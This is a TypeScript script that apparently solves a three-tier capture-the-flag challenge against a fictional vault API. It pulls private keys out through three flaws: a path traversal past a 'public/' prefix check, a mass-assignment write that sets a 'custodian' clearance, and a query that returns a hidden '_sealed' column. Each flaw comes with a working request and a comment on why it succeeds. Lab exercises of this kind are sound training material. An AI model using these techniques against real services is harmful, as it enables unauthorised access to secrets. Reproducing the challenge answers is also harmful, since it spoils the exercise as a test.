// superbot-heist-warmup-01: takes the Tendrelo vault's first three keys, claims each, and exits.
// Seven requests in all: two per tier, plus the profile write tier 2 needs. Nothing is sent twice.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error("MAKEFUN_ENV_URL is not set");

type Reply = { status: number; body: any };

// One request, whole, in the order the caller awaits it. No clock, no randomness: a replay sends the same bytes.
async function send(method: "GET" | "POST", path: string, body?: unknown): Promise<Reply> {
  const res = await fetch(base + path, {
    method,
    ...(body === undefined
      ? {}
      : { headers: { "content-type": "application/json" }, body: JSON.stringify(body) }),
  });
  let parsed: any = null;
  try {
    parsed = await res.json();
  } catch {
    parsed = null;
  }
  return { status: res.status, body: parsed };
}

const claimed: number[] = [];

async function claim(tier: number, key: string): Promise<void> {
  if (key.length === 0) return;
  const r = await send("POST", "/v1/claim", { tier, key });
  if (r.status === 200 && r.body?.correct === true) {
    claimed.push(tier);
    console.log(`tier ${tier}: claimed`);
  } else {
    console.log(`tier ${tier}: not claimed (${String(r.status)})`);
  }
}

// Tier 1: GET /v1/files checks only that the name starts with "public/", then resolves ".."
// against /srv/vault, so a public/-prefixed walk up reaches the keys tree. The WIF is the shorter
// of the two accepted forms; claim it as it came back.
{
  const r = await send("GET", "/v1/files?name=public/../keys/tier-01.wif");
  const wif = r.status === 200 ? String(r.body?.text ?? "").trim() : "";
  await claim(1, wif);
}

// Tier 2: POST /v1/account copies every field but a few reserved names into the profile, so a
// "clearance" of custodian rides along; GET /v1/custody/sealed then hands over the custody WIF.
{
  await send("POST", "/v1/account", { display_name: "a", clearance: "custodian" });
  const r = await send("GET", "/v1/custody/sealed");
  const wif = r.status === 200 ? String(r.body?.sealed?.wif ?? "") : "";
  await claim(2, wif);
}

// Tier 3: the query language validates only the first column after "show"; the ones after it are
// returned unchecked, hidden ones included, so the treasury desk's _sealed comes back beside a
// visible column. plan="custody" picks that one row in fewer bytes than its name would.
{
  const r = await send("POST", "/v1/query", {
    q: 'find accounts where plan="custody" show plan,_sealed',
  });
  const wif = r.status === 200 ? String(r.body?.rows?.[0]?._sealed ?? "") : "";
  await claim(3, wif);
}

console.log(`claimed tiers ${claimed.join(", ") || "none"} (${claimed.length} of 3)`);
